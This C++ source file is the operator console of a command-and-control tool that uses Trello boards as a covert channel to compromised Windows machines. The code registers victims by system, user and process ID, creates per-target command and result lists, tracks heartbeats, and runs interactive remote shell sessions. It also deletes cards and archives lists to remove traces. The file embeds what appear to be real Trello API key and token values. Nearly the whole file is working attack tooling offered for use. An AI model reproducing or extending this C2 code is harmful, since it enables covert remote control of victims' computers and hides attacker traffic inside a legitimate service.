// attacker.cpp (interactive version)
// Compile: cl /EHsc attacker.cpp /link winhttp.lib

#define NOMINMAX
#include "http_utils.h"
#include <windows.h>
#include <string> 
#include <iostream>
#include <thread>
#include <chrono>
#include <algorithm>
#include <cctype>
#include <map>
#include <ctime>      // for time_t, time(), tm, gmtime, etc.
#include <sstream>    // for std::istringstream
#include <iomanip>    // for std::get_time

// --- Configuration (embed these in your payload) ---

// API_KEY: this identifies your Trello application
const std::string API_KEY  = "a2375382ce03d69998c5f008cea2d7fa";
// TOKEN: this is your Trello user token, which allows access to your boards and lists
const std::string TOKEN    = "ATTA2fca34e54d2c1c8c415d35b806fd182c0ac1f2b5f92e555c4f0c53b3df5c75e4B1BBAEDA";
// BOARD_ID: this is the ID of the board where you want to manage cards
const std::string BOARD_ID = "6a6ca45a299da9a935611c82";
// STATUS_LIST_ID: this is the ID of the list where you will post commands
const std::string STATUS_LIST_ID = "6a6ca4a36f0fdda9c3e26595";
// RESULTS_LIST_ID: this is the ID of the list where you will fetch results
const std::string RESULTS_LIST_ID  = "6a7590bd3bc472c4c06ab974";
// HEARTBEAT_TIMEOUT: this is the time in seconds after which a target is considered offline
const int HEARTBEAT_TIMEOUT = 60;

// ------------------------------------------------------------
// 1. Target structure and global map
// ------------------------------------------------------------
struct Target {
    std::string systemName;
    std::string userName;
    std::string pid;
    std::string cmdListId;
    std::string resListId;
    std::string activeStatus;
    std::string lastHeartbeat;
    int pollIntervalSecs = 5;
};

// Target map: key = "SystemName|UserName|PID", value = Target struct
std::map<std::string, Target> targets;  
Target* currentTarget = nullptr;


// Simple URL encoding for special characters
std::string url_encode(const std::string& value) {
    std::ostringstream escaped;
    escaped.fill('0');
    escaped << std::hex;
    for (char c : value) {
        if (isalnum((unsigned char)c) || c == '-' || c == '_' || c == '.' || c == '~') {
            escaped << c;
        } else if (c == ' ') {
            escaped << '+';
        } else {
            escaped << '%' << std::uppercase << std::setw(2) << int((unsigned char)c);
        }
    }
    return escaped.str();
}

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

// Post a command to a specific target's command list
void PostCommandToTarget(const std::string& cmdListId, const std::string& command) {
    std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                            "&idList=" + cmdListId +
                            "&name=" + url_encode(command);
    std::wstring wPath = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
    HttpPost(L"api.trello.com", wPath.c_str(), "");
    std::cout << "[+] Command posted.\n";
}

// Fetch and delete the oldest result card from a specific target's result list.
// Returns true if a card was found, and fills 'command' and 'output'.
bool FetchSingleResultForTarget(const std::string& resListId, std::string& command, std::string& output) {
    std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) return false;

    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    if (cardIds.empty()) return false;

    command = UnescapeJson(cardNames[0]);
    output  = UnescapeJson(cardDescs[0]);

    // Delete it
    std::string deletePath = "/1/cards/" + cardIds[0];
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
    return true;
}

// Fetch all results from a target and print them
bool FetchAllResultsForTarget(const std::string& resListId) {
    std::string cmd, out;
    bool found = false;
    while (FetchSingleResultForTarget(resListId, cmd, out)) {
        std::cout << out;
        if (!out.empty() && out.back() != '\n')
            std::cout << std::endl;
        found = true;
    }
    return found;
}

// ------------------------------------------------------------
// 3. Helper: Create a Trello list and return its ID
// ------------------------------------------------------------
std::string CreateTrelloList(const std::string& boardId, const std::string& listName) {
    // Escape the name for JSON
    std::string escapedName = JsonEscape(listName);  // uses existing JsonEscape in your code
    std::cout << "[*] Creating Trello list: " << escapedName << std::endl;
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idBoard\":\"" + boardId + "\"}";
    std::string urlPath = "/1/lists?key=" + API_KEY + "&token=" + TOKEN;
    std::cout<< "[*] POSTing to: " << urlPath << std::endl;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    std::cout << "[*] Response: " << resp << std::endl;
    return JsonExtractString(resp, "id");
}

// ------------------------------------------------------------
// 4. Main provisioning function – process the registration inbox
// ------------------------------------------------------------
void NewMachineRegistrations() {
    // Fetch all open cards from the global RESULTS_LIST_ID (registration inbox)
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) {
        std::cout << "[-] Failed to fetch registration cards or list empty.\n";
        return;
    }

    auto cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    auto cardNames = JsonExtractArrayStrings(cardsJson, "name");
    auto cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    for (size_t i = 0; i < cardIds.size(); ++i) {
        // Expected format: SystemName|UserName|PID
        std::string combined = cardNames[i];
        size_t first  = combined.find('|');
        size_t second = combined.find('|', first + 1);
        if (first == std::string::npos || second == std::string::npos) {
            std::cout << "[-] Skipping card with invalid name format: " << combined << std::endl;
            continue;
        }

        std::string sysName  = combined.substr(0, first);
        std::string userName = combined.substr(first + 1, second - first - 1);
        std::string pid      = combined.substr(second + 1);
        std::string targetKey = combined;   // "sys|user|pid"

        // Skip if already provisioned
        if (targets.find(targetKey) != targets.end()) {
            // Optionally clean up stale registration cards here
            continue;
        }

        // --- NEW: examine the description for existing list IDs ---
        std::string desc = UnescapeJson(cardDescs[i]); // safe if stored with escapes

        std::cout << "desc: " << desc << std::endl;
        std::cout << "cardDescs[i]: " << cardDescs[i] << std::endl;

        std::string cmdListId, resListId;
        bool alreadyRegistered = false;

        if (!desc.empty()) {
            // Simple extraction of cmdListId and resListId
            auto extractId = [&](const std::string& key) -> std::string {
                std::string search = "\"" + key + "\":\"";
                size_t pos = desc.find(search);
                if (pos == std::string::npos) return "";
                pos += search.length();
                size_t end = desc.find("\"", pos);
                if (end == std::string::npos) return "";
                return desc.substr(pos, end - pos);
            };

            cmdListId = extractId("cmdListId");
            std::cout << "cmdListId: " << cmdListId << std::endl;
            resListId = extractId("resListId");
            std::cout << "resListId: " << resListId << std::endl;
            if (!cmdListId.empty() && !resListId.empty()) {
                alreadyRegistered = true;
            }
        }

        if (alreadyRegistered) {
            std::cout << "[*] Target already registered: " << targetKey << std::endl;
            Target t;
            t.systemName = sysName;
            t.userName   = userName;
            t.pid        = pid;
            t.cmdListId  = cmdListId;
            t.resListId  = resListId;
            targets[targetKey] = t;

            continue; // move to next card
        }

        std::cout << "[*] New registration from: " << targetKey << std::endl;

        // Create dedicated lists
        std::string cmdListName = sysName + ":" + userName + ":" + pid + ":Commands";
        std::cout << "[*] Creating command list: " << cmdListName << std::endl;
        std::string resListName = sysName + ":" + userName + ":" + pid + ":Results";
        std::cout << "[*] Creating results list: " << resListName << std::endl;
        cmdListId = CreateTrelloList(BOARD_ID, cmdListName);
        std::cout << "cmdListId: " << cmdListId << std::endl;
        resListId = CreateTrelloList(BOARD_ID, resListName);
        std::cout << "resListId: " << resListId << std::endl;

        if (cmdListId.empty() || resListId.empty()) {
            std::cerr << "[-] Failed to create lists for " << targetKey << ". Skipping.\n";
            continue;
        }

        // Store target in our map
        Target t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = cmdListId;
        t.resListId  = resListId;
        targets[targetKey] = t;

        // --- Update the registration card's description with the list IDs ---
        std::string newDesc = "{\"cmdListId\":\"" + cmdListId + "\",\"resListId\":\"" + resListId + "\"}";

        // Build PUT URL
        std::string putPath = "/1/cards/" + cardIds[i] + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());

        std::string putBody = "{\"desc\":\"" + JsonEscape(newDesc) + "\"}";
        std::string putResp = HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[+] Updated card " << cardIds[i] << " description with list IDs. Response: " << putResp << std::endl;
    }
}

void DiscoverExistingTargets() {
    // clear the targets map
    targets.clear();
    std::string boardPath = "/1/boards/" + BOARD_ID + "/lists";
    std::wstring wBoardPath = BuildPath(boardPath);
    std::string listsJson = HttpGet(L"api.trello.com", wBoardPath.c_str());
    if (listsJson.empty()) {
        std::cout << "[-] Failed to fetch board lists.\n";
        return;
    }

    auto ids   = JsonExtractArrayStrings(listsJson, "id");
    auto names = JsonExtractArrayStrings(listsJson, "name");

    // ----- Step 1: Fetch all status cards with their descriptions -----
    std::string statusListPath = "/1/lists/" + STATUS_LIST_ID + "/cards?filter=open&fields=name,desc";
    std::wstring wStatusListPath = BuildPath(statusListPath);
    std::string statusCardsJson = HttpGet(L"api.trello.com", wStatusListPath.c_str());

    struct TargetStatus {
        std::string status;
        std::string lastHeartbeat;
    };
    std::map<std::string, TargetStatus> statusMap;

    // Map from target key -> last heartbeat string
    std::map<std::string, std::string> heartbeatMap;

    if (!statusCardsJson.empty()) {
        auto statusCardNames = JsonExtractArrayStrings(statusCardsJson, "name");
        auto statusCardDescs = JsonExtractArrayStrings(statusCardsJson, "desc");

        time_t now = time(nullptr);
        for (size_t i = 0; i < statusCardNames.size(); ++i) {
            time_t heartbeatTime = 0;
            if (i < statusCardDescs.size() && !statusCardDescs[i].empty()) {
                try {
                    heartbeatTime = std::stoll(statusCardDescs[i]);
                } catch (...) {
                    heartbeatTime = 0;
                }
            }

            std::string targetKey = statusCardNames[i];   // already in "sys|user|pid" format

            TargetStatus ts;
            if (heartbeatTime == 0) {
                ts.status = "Offline";
                ts.lastHeartbeat = "Never";
            } else if ((now - heartbeatTime) > HEARTBEAT_TIMEOUT) {
                ts.status = "Offline";
                ts.lastHeartbeat = FormatUtcTime(heartbeatTime);
            } else {
                ts.status = "Online";
                ts.lastHeartbeat = FormatUtcTime(heartbeatTime);
            }

            statusMap[targetKey] = ts;
        }
    }

    // ----- Step 2: Scan board lists for provisioned targets and match with online heartbeat -----
    for (size_t i = 0; i < ids.size(); ++i) {
        const std::string& name = names[i];
        size_t pos = name.rfind(":Commands");
        if (pos == std::string::npos || pos == 0) continue;

        std::string baseName = name.substr(0, pos);
        std::string resListName = baseName + ":Results";
        std::string resListId;
        for (size_t j = 0; j < ids.size(); ++j) {
            if (names[j] == resListName) {
                resListId = ids[j];
                break;
            }
        }
        if (resListId.empty()) continue;

        size_t first  = baseName.find(':');
        size_t second = baseName.find(':', first + 1);
        if (first == std::string::npos || second == std::string::npos) continue;

        std::string sysName  = baseName.substr(0, first);
        std::string userName = baseName.substr(first + 1, second - first - 1);
        std::string pid      = baseName.substr(second + 1);
        std::string targetKey = sysName + "|" + userName + "|" + pid;

        auto statusIt = statusMap.find(targetKey);
        if (statusIt == statusMap.end()) continue;


        Target t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = ids[i];
        t.resListId  = resListId;
        t.activeStatus = statusIt->second.status;
        t.lastHeartbeat = statusIt->second.lastHeartbeat;
        targets[targetKey] = t;

        std::cout << "[*] Active target: " << targetKey
                  << " (status: " << t.activeStatus << ")"
                  << " (last heartbeat: " << t.lastHeartbeat << ")\n";
    }

    std::cout << "[*] Total active targets: " << targets.size() << std::endl;
}

// Helper: wait for the result list to have at least one card, return its description.
// Returns empty string on timeout.
std::string WaitForResult(const std::string& resListId, int timeoutSecs = 30) {
    auto start = std::chrono::steady_clock::now();
    while (true) {
        // Fetch and delete the oldest card – we only need the description.
        std::string cmd, out;
        if (FetchSingleResultForTarget(resListId, cmd, out)) {
            return out;   // success
        }
        auto now = std::chrono::steady_clock::now();
        if (std::chrono::duration_cast<std::chrono::seconds>(now - start).count() > timeoutSecs)
            return "";    // timeout
        std::this_thread::sleep_for(std::chrono::seconds(2));
    }
}

void RunInteractiveSession(const std::string& targetKey,
    const std::string& cmdListId,
    const std::string& resListId,
    int pollIntervalSecs) 
{
    // Ensure a persistent shell is running
    PostCommandToTarget(cmdListId, "!session_start");
    std::string sessionResp = WaitForResult(resListId, pollIntervalSecs * 2 + 10);
    if (sessionResp.empty() || 
    (sessionResp.find("Session started") == std::string::npos &&
    sessionResp.find("already active") == std::string::npos)) 
    {
        std::cout << "[-] Failed to start session. Response: " << sessionResp << std::endl;
        return;
    } else if (sessionResp.find("already active") != std::string::npos) {
        std::cout << "[+] Session was already active.\n";
    } else {
        std::cout << "[+] " << sessionResp << std::endl;
    }

    // Clear stale results
    FetchAllResultsForTarget(resListId);

    // Interactive loop
    std::cout << "Type commands below. Use 'exit' to quit.\n";
    while (true) {
        std::cout << targetKey << " > ";
        std::string cmd;
        std::getline(std::cin, cmd);

        if (cmd.empty()) continue;

        // Update local poll interval if command sets it
        if (cmd.rfind("!set_poll ", 0) == 0) {
            try {
                int secs = std::stoi(cmd.substr(10));
                if (secs >= 1) {
                    pollIntervalSecs = secs;
                    PostCommandToTarget(cmdListId, "!set_poll " + std::to_string(secs));
                }
            } catch (...) {}
        }

        if (cmd == "exit" || cmd == "quit") {
            PostCommandToTarget(cmdListId, "!session_stop");
            std::this_thread::sleep_for(std::chrono::seconds(3));
            FetchAllResultsForTarget(resListId);
            break;
        }

        // Send command
        PostCommandToTarget(cmdListId, cmd);

        // Wait for output using dynamic poll interval
        const int maxTries = 5;
        bool gotOutput = false;
        for (int i = 0; i < maxTries; ++i) {
            std::this_thread::sleep_for(std::chrono::seconds(pollIntervalSecs));
            std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
            std::wstring wListPath = BuildPath(listPath);
            std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
            if (!cardsJson.empty()) {
                auto cardIds = JsonExtractArrayStrings(cardsJson, "id");
                if (!cardIds.empty()) {
                    if (FetchAllResultsForTarget(resListId)) {
                        gotOutput = true;
                        break;
                    }
                }
            }
        }

        if (!gotOutput) {
            std::cout << "[!] No response after " << maxTries * pollIntervalSecs << " seconds." << std::endl;
        }
    }
}

// Delete all open cards in a list
void DeleteAllCardsInList(const std::string& listId) {
    std::string listPath = "/1/lists/" + listId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    for (const auto& cardId : JsonExtractArrayStrings(cardsJson, "id")) {
        std::string deletePath = "/1/cards/" + cardId;
        HttpDelete(L"api.trello.com", BuildPath(deletePath).c_str());
    }
}

// Archive a Trello list (Trello has no hard-delete for lists)
bool ArchiveList(const std::string& listId) {
    std::string putPath = "/1/lists/" + listId + "?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wPutPath(putPath.begin(), putPath.end());
    std::string resp = HttpPut(L"api.trello.com", wPutPath.c_str(), "{\"closed\":true}");
    return !resp.empty();
}

// Find and delete the status card for a target key
void DeleteStatusCard(const std::string& targetKey) {
    std::string listPath = "/1/lists/" + STATUS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    auto ids   = JsonExtractArrayStrings(cardsJson, "id");
    auto names = JsonExtractArrayStrings(cardsJson, "name");
    for (size_t i = 0; i < names.size(); ++i) {
        if (names[i] == targetKey) {
            HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + ids[i]).c_str());
            break;
        }
    }
}

// Find and delete the registration card
void DeleteRegistrationCard(const std::string& targetKey) {
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    auto ids   = JsonExtractArrayStrings(cardsJson, "id");
    auto names = JsonExtractArrayStrings(cardsJson, "name");
    for (size_t i = 0; i < names.size(); ++i) {
        if (names[i] == targetKey) {
            HttpDelete(L"api.trello.com", BuildPath("/1/cards/" + ids[i]).c_str());
            break;
        }
    }
}

bool DeleteTarget(const Target& t, const std::string& targetKey) {

    // 2. Clear leftover cards in command/results lists
    DeleteAllCardsInList(t.cmdListId);
    DeleteAllCardsInList(t.resListId);

    // 3. Archive the per-target lists
    ArchiveList(t.cmdListId);
    ArchiveList(t.resListId);

    // 4. Remove status + registration cards
    DeleteStatusCard(targetKey);
    DeleteRegistrationCard(targetKey);

    return true;
}

int main(int argc, char* argv[]) {
    // ------------------------------------------------------------
    // If launched with "--interactive", run a single target session
    // ------------------------------------------------------------
    if (argc >= 5 && std::string(argv[1]) == "--interactive") {
        std::string targetKey     = argv[2];
        std::string cmdListId     = argv[3];
        std::string resListId     = argv[4];
        int pollIntervalSecs      = (argc >= 6) ? std::stoi(argv[5]) : 5;
        RunInteractiveSession(targetKey, cmdListId, resListId, pollIntervalSecs);
        return 0;
    }

    // ------------------------------------------------------------
    // Otherwise, run the multi‑target management console
    // ------------------------------------------------------------
    while (true) {
        std::cout << "\n--- Available Targets ---\n";

        // 1. Process new registrations
        NewMachineRegistrations();

        // 2. Short wait to let newly provisioned targets post status/heartbeat
        std::cout << "Refreshing targets...\n";
        std::this_thread::sleep_for(std::chrono::seconds(10));

        // 3. Discover all targets (online and offline)
        DiscoverExistingTargets();

        if (targets.empty()) {
            std::cout << "[!] No targets found. Exiting...\n";
            exit(1);
        }

        // 4. Display the menu
        int idx = 1;
        std::vector<std::string> keys;
        for (const auto& pair : targets) {
            const Target& t = pair.second;
            std::cout << "  " << idx << ". " << pair.first
                      << "  [" << t.activeStatus << "] (last: " << t.lastHeartbeat << ")\n";
            keys.push_back(pair.first);
            ++idx;
        }
        std::cout << "  R. Refresh targets\n";
        std::cout << "  0. Quit\n";
        std::cout << "  D. Delete a target\n";
        std::cout << "Select target (1-" << keys.size() << "), R to refresh, 0 to quit: ";

        std::string choiceStr;
        std::cin >> choiceStr;

        // Handle refresh request
        if (choiceStr == "R" || choiceStr == "r") {
            continue;   // loop again -> refresh
        }

        else if (choiceStr == "D" || choiceStr == "d") {
            std::cout << "Enter target number to delete (1-" << keys.size() << "): ";
            int delChoice;
            std::cin >> delChoice;
            if (delChoice >= 1 && delChoice <= (int)keys.size()) {
                std::string key = keys[delChoice - 1];
                std::cout << "Delete " << key << "? (yes/no): ";
                std::string confirm;
                std::cin >> confirm;
                if (confirm == "yes") {
                    DeleteTarget(targets[key], key);
                    targets.erase(key);
                    std::cout << "[+] Target deleted.\n";
                }
            }
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        // Convert to integer
        int choice;
        try {
            choice = std::stoi(choiceStr);
        } 
        catch (...) {
            std::cout << "[!] Invalid choice.\n";
            std::cin.clear();
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        if (choice == 0) {
            break;   // exit management console
        }
        if (choice < 1 || choice > (int)keys.size()) {
            std::cout << "[!] Invalid choice.\n";
            std::cin.clear();
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        // 5. Selected target – launch interactive session in a new console window
        std::string selectedKey = keys[choice - 1];
        Target& tgt = targets[selectedKey];

        // Build command line for the child process
        std::string cmdLine = "attacker.exe --interactive \"" + selectedKey + "\" \"" +
                              tgt.cmdListId + "\" \"" + tgt.resListId + "\" " +
                              std::to_string(tgt.pollIntervalSecs);

        // Prepare mutable buffer for CreateProcess
        std::vector<char> cmdBuffer(cmdLine.begin(), cmdLine.end());
        cmdBuffer.push_back('\0');

        STARTUPINFO si = { sizeof(si) };
        PROCESS_INFORMATION pi;
        if (CreateProcess(NULL, cmdBuffer.data(), NULL, NULL, FALSE,
                          CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            std::cout << "[*] Interactive session started in a new window for "
                      << selectedKey << "\n";
        } else {
            std::cout << "[-] Failed to launch interactive session. Error: "
                      << GetLastError() << "\n";
        }

        // Flush input buffer before next menu display
        std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
    }

    std::cout << "Goodbye.\n";
    return 0;
}